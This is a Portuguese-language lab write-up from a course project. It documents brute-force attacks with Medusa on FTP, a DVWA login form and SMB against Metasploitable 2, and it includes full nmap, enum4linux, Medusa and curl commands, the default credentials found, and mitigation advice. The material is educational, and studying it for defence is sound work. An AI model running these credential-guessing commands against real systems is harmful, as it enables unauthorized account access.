# Ataque de Força Bruta Kali Linux e Medusa 

Curso Santander Ciberseguraça do Zero à Prática 

Projeto prático desenvolvido para o desafio de código da Dio, simulando cenários de ataque de força bruta em ambiente controlado. Utilizando Kali Linux e a ferramenta do Medusa contra máquinas vulneráveis (Metasploitable 2 e DVWA). 

## 🎯 Objetivo 

Compreender na prática como funcionam os ataques de força bruta contra diferentes serviços (FTp, formulário Web, SMB), utilizando o Medusa, e documentar evidências técnicas. 

## 🖥️ Laboratório  

| Item | Descrição | 
|---|---| 
| Hipervisor | VitualBox | 
| Máquina atacante | Kali Linux — IP: `192.168.0.1` | 
| Máquina alvo | Metasploitable 2 — IP: `192.168.0.31` | 
| Tipo de rede | Bridge (placa em modo Bridge, ambas as VMs na mesma rede local) | 
| Ferramentas | Medusa, Nmap, DVWA | 

## 🔍 Reconhecimento  

Foi feito o escaneamento das portas do alvo antes do ataque, direcionando o nmap para os serviços que seriam testados. 

```bash  

nmap -sV -p 21,22,80,445,139 192.168.0.31 

``` 

**Explicação das portas escaneadas:** 

| Porta | Serviço | Relevância para o desafio | 
|---|---|---| 
| 21/tcp | FTP | Alvo do ataque de força bruta #1 | 
| 22/tcp | SSH | Verificado como serviço presente no ambiente | 
| 80/tcp | HTTP | Onde roda o DVWA — alvo do ataque #2 | 
| 139/tcp | NetBIOS (SMB) | Suporte à enumeração/ataque SMB | 
| 445/tcp | SMB | Alvo da enumeração de usuários e password spraying (#3) | 


**Resultado (resumo):** 

- 21/tcp open ftp vsftpd 2.3.4 
- 22/tcp open ssh OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0) 
- 80/tcp open http Apache httpd 2.2.8 ((Ubuntu)DAV/2) 
- 139/tcp open netbios-ssn Samba smbd 3.X (workgroup: WORKGROUP) 
- 445/tcp open netbios-ssn Samba smbd 3.X (workgroup: WORKGROUP) 

## 📋 Wordlists Utilizadas 

Listas criadas manualmente usando o `echo -e`, direto do terminal, combinando nomes de usuários e senhas comuns/fracas (cenários típicos de ambiente vulnerável como o Metasploitable 2). Foram usados dois pares de arquivos: um para os ataques de FTP/DVWA, e outro específico para o password spraying em SMB. 

``` 
echo -e "user\msfadmin\nadmin\nroot" > users.txt 
echo -e "n123456\msfadmin\npassword\nadmin" > pass.txt 
``` 

> Os arquivos estão disponíveis na pasta [`/wordlists`](./wordlists). 

## 🚨 Ataques Realizados 

### 1. Força Bruta em FTP 

**Comando utilizado:**
``` 
medusa -h 192.168.0.31 -U users.txt -P pass.txt -m ftp -t 6 
``` 

**Explicação dos parâmetros:** 

- `-h` → IP do host alvo (`192.168.0.31`, Metasploitable 2) 
- `-U` → arquivo com a wordlist de usuários 
- `-P` → arquivo com a wordlist de senhas 
- `-m` → serviço/módulo utilizado (ftp) 
- `-t` → número de tentativas/threads simultâneas (6) 

**Resultado** 

O Medusa testou as combinações das wordlists e encontrou uma credencial válida logo nas primeiras tentativas: 

``` 
ACCOUNT FOUND: [ftp] Host: 192.168.0.4 User: msfadmin Password: msfadmin [SUCCESS] 
``` 

✅ **Credencial válida encontrada:**  

`msfadmin` / `msfadmin` 

Esse resultado confirma uma vulnerabilidade clássica do Metasploitable 2: o usuário padrão `msfadmin` está configurado com uma senha fraca e idêntica ao próprio nome de usuário, tornando-o um alvo fácil para ataques de força bruta. 

![Resultado ataque FTP](imagens/medusa-h_wordlist.png/) 

### 2. Automação de tentativas no formulário web (DVWA) 

Essa etapa surgiu muitas dúvida sobre a tentativas, trouxe múltiplas tentativas até chegar numa conclusão - o processo completo de tentativa e erro foi documento abaixo, pois cada etapa foi um aprendizado técnico adquirido. 

--- 

#### 🔹 1ª tentativa — módulo errado (`http` em vez de `web-form`) 

**Comando utilizado:** 
``` 
medusa -h 192.168.0.31 -U users.txt -P pass.txt -M http -m FORM:/dvwa/login.php -m Fail=Login Failed -t 6 
``` 

**Explicação dos parâmetros (como pensado originalmente):** 
- `-h` → IP do host alvo (`192.168.0.31`, onde roda o DVWA) 
- `-U` → arquivo com a wordlist de usuários 
- `-P` → arquivo com a wordlist de senhas 
- `-M http` → módulo HTTP do Medusa 
- `-m FORM:/dvwa/login.php` → caminho do formulário de login 
- `-m Fail=Login Failed` → string para identificar tentativa falha 
- `-t` → número de tentativas/threads simultâneas (6) 

**Resultado:** 

A execução retornou avisos de parâmetros não reconhecidos: 

``` 
WARNING: Invalid method: PAGE. 
WARNING: Invalid method: FORM. 
WARNING: Invalid method: FAIL=Login failed. 
``` 

E, em seguida, **todas** as combinações de usuário/senha foram marcadas como `[SUCCESS]`, incluindo senhas claramente erradas (ex: `qwerty` para todos os usuários): 

``` 
ACCOUNT FOUND: [http] Host: 192.168.0.31 User: users Password: qwerty [SUCCESS] 
ACCOUNT FOUND: [http] Host: 192.168.0.31 User: msfadmin Password: 123456 [SUCCESS]... 
``` 

![Resultado 1ª tentativa — DVWA](imagens/1tentativaHTTP.png) 

**Análise — falso positivo identificado:** o resultado acima **não é um sucesso real**. Os parâmetros `PAGE`, `FORM` e `FAIL` pertencem ao módulo **`web-form`**, não ao módulo **`http`** genérico (usado para autenticação HTTP Basic/Digest). O módulo `http` ignorou essas configurações (daí os avisos `Invalid method`) e, sem critério válido para identificar falha de login, passou a considerar **qualquer tentativa como bem-sucedida**. 

**Lição aprendida:** o módulo do Medusa precisa ser compatível com o tipo de autenticação do alvo — `http` para autenticação HTTP Basic/Digest, `web-form` para formulários de login em páginas web (como o do DVWA). 

--- 

#### 🔹 2ª tentativa — correção do módulo, mas parâmetros ainda separados 

```bash 
medusa -h 192.168.0.31 -U users.txt -P pass.txt -M web-form -m FORM:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FORM=Login failed' -t 6 
``` 

**Resultado:** 

``` 
WARNING: Invalid method: FAIL=Login failed. 
ERROR: The answer was NOT successfully received, understood, and accepted while trying msfadmin password: error code 404 
``` 

**Análise:** ainda não funcionou, por dois motivos de sintaxe: 

1. **Parâmetro `FORM` duplicado**: o módulo `web-form` espera **um único** `-m FORM:...`, com página + dados do formulário + indicador de falha juntos, separados por `:`. Usar dois `-m FORM` faz o segundo sobrescrever o primeiro, gerando requisição malformada (erro 404). 
2. **Parâmetro de falha errado**: o nome correto é **`F=`**, não `FAIL=`.

--- 

#### 🔹 3ª tentativa — sintaxe corrigida, ainda 404 

```bash 
medusa -h 192.168.0.31 -U users.txt -P pass.txt -M web-form -m FORM:'/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login Fail' -t 6 
``` 

**Resultado:** 

``` 
ERROR: The answer was NOT successfully received, understood, and accepted while trying users 123456: error code 404 
ERROR: The answer was NOT successfully received, understood, and accepted while trying users password: error code 404 
ERROR: The answer was NOT successfully received, understood, and accepted while trying msfadmin password: error code 404 
``` 

**Análise:** a sintaxe do Medusa já estava correta (único parâmetro `FORM`), e o caminho `/dvwa/login.php` foi reconfirmado como certo ao inspecionar o código-fonte da tela de login no navegador. Mesmo assim, **toda requisição retornou 404** — ou seja, o problema não era mais de sintaxe do comando. 

--- 

#### 🔹 4ª tentativa — diagnóstico com `curl` (solução encontrada) 

Para isolar se o problema era do Medusa ou do servidor, a mesma requisição foi reproduzida manualmente com `curl`: 

```bash 
curl -v -X POST http://192.168.0.31/dvwa/login.php -d "username=admin&password=password&Login=Login" 
``` 

**Resultado:** 

``` 
> POST /dvwa/login.php HTTP/1.1 
> Host: 192.168.0.31 
... 
< HTTP/1.1 302 Found 
< Server: Apache/2.2.8 (Ubuntu) DAV/2 
< Set-Cookie: PHPSESSID=...; path=/ 
< Set-Cookie: security=high 
< Location: index.php 
``` 

Um `302 Found` redirecionando para `index.php`, com cookie de sessão válido, é exatamente o comportamento do DVWA em um **login bem-sucedido**. 

✅ **Credencial válida confirmada: `admin` / `password`** — as credenciais padrão do próprio DVWA (indicadas na tela de login: *"Hint: default username is 'admin' with password 'password'"*) continuam ativas no ambiente. 

--- 

#### 📝 Observações: por que o Medusa falhava e o `curl` não 

O `curl` usa HTTP/1.1 e envia automaticamente o cabeçalho `Host:`. O módulo `web-form` do Medusa (nessa versão) monta a requisição em HTTP/1.0, sem incluir esse cabeçalho. Como o Apache 2.2.8 pode rotear requisições por *virtual host* baseado no cabeçalho `Host`, a ausência dele faz a requisição cair em um host padrão sem o DVWA mapeado — resultando no 404 visto nas tentativas 2 e 3. Essa é uma limitação de compatibilidade conhecida entre ferramentas HTTP mais antigas e servidores com *name-based virtual hosting*. 

--- 

#### ✅ Conclusão desta etapa 

O ataque automatizado via Medusa não pôde ser validado diretamente nesse ambiente, devido a uma incompatibilidade entre o módulo `web-form` e a configuração do servidor Apache (ausência do cabeçalho `Host:` em requisições HTTP/1.0). A vulnerabilidade de **credenciais padrão não alteradas** foi confirmada por meio de validação manual com `curl`, reproduzindo a mesma lógica de um ataque de força bruta (testar credenciais conhecidas/fracas contra o formulário de login). 

**Aprendizados desta etapa:** 

1. A importância de entender a sintaxe correta de cada módulo do Medusa (`http` vs. `web-form`) antes de interpretar os resultados 

2. Como isolar problemas de ferramenta vs. problemas de servidor usando `curl` como referência de diagnóstico 

3. Que credenciais padrão não alteradas continuam sendo uma das vulnerabilidades mais simples — e mais exploradas — em ambientes reais 

### 3. Enumeração de usuários e Password Spraying em SMB 

**Wordlists utilizadas nesta etapa:** 

- `smb_users.txt` — nomes de usuário testados/enumerados no serviço SMB 
- `senhas_spray.txt` — pequena lista de senhas comuns, usada na técnica de password spraying 

**Enumeração de usuários:** 

```bash 
enum4linux -a 192.168.0.31 | tee enum4_output.txt 
``` 

**Password spraying:** 

```bash 
medusa -h 192.168.0.31 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50 
``` 

**Explicação dos parâmetros:** 

- `-h` → IP do host alvo (`192.168.0.31`, Metasploitable 2) 
- `-U` → wordlist de usuários (`smb_users.txt`) 
- `-P` → wordlist de senhas (`senhas_spray.txt`) 
- `-M smbnt` → módulo do Medusa para autenticação SMB (NTLM) 
- `-t 2` → número de logins simultâneos **por host** (mantido baixo, 2, para reduzir o risco de bloqueio de conta — coerente com a lógica de password spraying) 
- `-T 50` → número de hosts testados em paralelo (50) — não tem muito efeito aqui por haver só 1 alvo, mas é um parâmetro de escala do Medusa para testes com múltiplos hosts 

**Resultado:** 

O enum4linux foi executado e completou a enumeração do alvo. Os nomes de usuário testados no smb_users.txt incluíam contas típicas do Metasploitable 2: users, msfadmin, service. 

O Medusa testou as combinações via password spraying e encontrou uma credencial válida: 

``` 
ACCOUNT FOUND: [smbnt] Host: 192.168.0.31 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)] 
``` 

✅ **Credencial válida encontrada:** `msfadmin` / `msfadmin`, com acesso confirmado ao compartilhamento administrativo **`ADMIN$`** — ou seja, acesso administrativo total ao compartilhamento SMB da máquina. 
 
Esse resultado reforça o mesmo padrão identificado no ataque de FTP: o usuário `msfadmin`, criado por padrão no Metasploitable 2, usa uma senha idêntica ao próprio nome de usuário — uma prática insegura que se repete em múltiplos serviços da mesma máquina. 

![Enumeração e ataque SMB](imagens/enumeracaoSMBePasswordSpraying.png) 

## ✅ Validação de Acessos 

Cada credencial encontrada pelo Medusa foi validada manualmente, de forma independente da ferramenta, para confirmar que os resultados não eram falsos positivos. 

### FTP — `msfadmin` / `msfadmin` 

```bash 
ftp 192.168.0.31 
``` 

``` 
Connected to 192.168.0.31. 
220 (vsFTPd 2.3.4) 
Name (192.168.0.31:tibalt): msfadmin 
331 Please specify the password. 
Password: 
230 Login successful. 
Remote system type is UNIX. 
``` 

`230 Login successful` confirma o acesso via FTP com a credencial encontrada. 

### DVWA (web) — `admin` / `password` 

Login realizado diretamente pelo navegador, confirmando o resultado já validado via `curl`: 

- Usuário autenticado: `admin` 
- Mensagem exibida pela aplicação: *"You have logged in as 'admin'"* 
- Nível de segurança do DVWA: `high` 

### SMB — `msfadmin` / `msfadmin` 

```bash 
smbclient -L //192.168.0.31 -U msfadmin 
``` 

``` 
Sharename       Type      Comment 
---------       ----      ------- 
print$          Disk      Printer Drivers 
tmp             Disk      oh noes! 
opt             Disk 
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian)) 
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian)) 
msfadmin        Disk      Home Directories 
``` 

A listagem de compartilhamentos retornou com sucesso, incluindo o compartilhamento administrativo `ADMIN$` e o diretório pessoal `msfadmin`, confirmando o acesso válido via SMB com a credencial encontrada. 

**Resumo das validações:** 


| Serviço | Credencial | Validação | Resultado | 
|---|---|---|---| 
| FTP | `msfadmin` / `msfadmin` | Login manual via `ftp` | `230 Login successful` | 
| DVWA (web) | `admin` / `password` | Login manual via navegador + `curl` | Sessão autenticada confirmada | 
| SMB | `msfadmin` / `msfadmin` | Listagem de shares via `smbclient` | Acesso a `ADMIN$` confirmado | 

## 🛡️ Recomendações de Mitigação 

- **Trocar credenciais padrão**: o achado mais direto deste projeto — o DVWA testado mantinha o usuário/senha padrão (`admin`/`password`), que é publicamente conhecido na documentação da ferramenta. Qualquer sistema real deve ter suas credenciais padrão alteradas antes de entrar em produção 
- **Bloqueio por tentativas (account lockout)**: bloquear a conta após X tentativas falhas 
- **Rate limiting**: limitar a quantidade de tentativas de login por IP/tempo 
- **Fail2ban**: ferramenta para banir IPs com comportamento suspeito 
- **Políticas de senha forte**: exigir senhas complexas e com expiração 
- **Autenticação multifator (MFA)**: adicionar uma camada extra além de usuário/senha 
- **Desabilitar serviços desnecessários**: ex. FTP anônimo, SMBv1 
- **Monitoramento e alertas**: logs de tentativas de login para detecção precoce 

## 📚 Aprendizados 

Esse projeto me trouxe uma clareza grande sobre o meu próprio comportamento em relação à segurança: a importância de não usar senhas fracas ou repetidas e de sempre desconfiar de comportamentos estranhos, seja de uma pessoa ou de uma máquina. Da mesma forma que eu desconfiaria de alguém me pedindo informações pessoais do nada (um golpe de engenharia social, por exemplo), aprendi que também preciso manter essa mesma desconfiança em relação ao comportamento de sistemas e ferramentas — não é só sobre "segurança" da máquina, é sobre não confiar cegamente no que ela está me retornando. 

Isso ficou muito claro na prática: durante os testes, o Medusa me retornou um resultado de sucesso no ataque ao DVWA que, na verdade, era um falso positivo — a ferramenta estava configurada errada e marcava qualquer tentativa como válida. Se eu tivesse aceitado aquele resultado sem questionar, teria documentado uma informação errada. Isso me ensinou que **observar e verificar** é mais importante do que simplesmente rodar um comando e aceitar a saída. Quando o ataque automatizado não funcionou como esperado, precisei validar manualmente (com `curl`, `ftp` e `smbclient`) se as credenciais realmente funcionavam — e foi exatamente esse processo de verificação manual que confirmou os acessos de verdade, fugindo um pouco do objetivo inicial de "só rodar a ferramenta", mas me ensinando mais sobre como as coisas funcionam por trás. 

Se fosse repetir esse processo, a principal mudança seria na minha própria higiene de segurança: usar senhas mais fortes e não repetir a mesma senha em logins diferentes — algo que ficou evidente ao ver como uma única credencial fraca (`msfadmin`/`msfadmin`) se repetia em mais de um serviço da mesma máquina, facilitando o trabalho de quem ataca. Além disso, do lado de quem defende um sistema, eu colocaria camadas extras de proteção: autenticação multifator (MFA), como uma "segurança dobrada" além da senha; bloqueio de IPs que demonstram comportamento ofensivo (muitas tentativas de login em pouco tempo); e um limite de tentativas de login por conta, travando o acesso depois de X tentativas erradas. Essas três medidas juntas teriam dificultado bastante o tipo de ataque automatizado que eu fiz neste projeto. 

Em termos de segurança ofensiva e defensiva, o principal insight foi perceber os dois lados da mesma moeda: do lado ofensivo, um ataque de força bruta só é tão bom quanto a configuração da ferramenta e a validação dos resultados; do lado defensivo, a maior vulnerabilidade que encontrei não foi sofisticada — foi simplesmente credencial padrão/fraca não alterada, o tipo de falha mais simples de evitar e, ainda assim, uma das mais comuns na prática. 

---

## 📂 Estrutura do Repositório
 
```
.
├── README.md
├── images/
│   ├── 1tentativaHTTP.png
│   ├── 2tentativaWEBFORM.png
│   ├── 3tentativaSINTAXECORRETA.png
│   ├── 4tentativaCURL.png
│   ├── dvwalogin.png
│   ├── enum4linux_output.png
│   ├── enumeracaoSMBePasswordSpraying.png
│   ├── ftpIP.png
│   ├── medusa-_wordlist.png
│   ├── imagens/mesudaSMBpasswordspray.png
│   ├── nmap.png
│   └── smbclient.png
└── wordlists/
    ├── users.txt
    ├── pass.txt
    ├── smb_users.txt
    ├── enum4_output.txt
    └── senhas_spray.txt
```
 
## 🔗 Referências
 
- [Kali Linux](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/)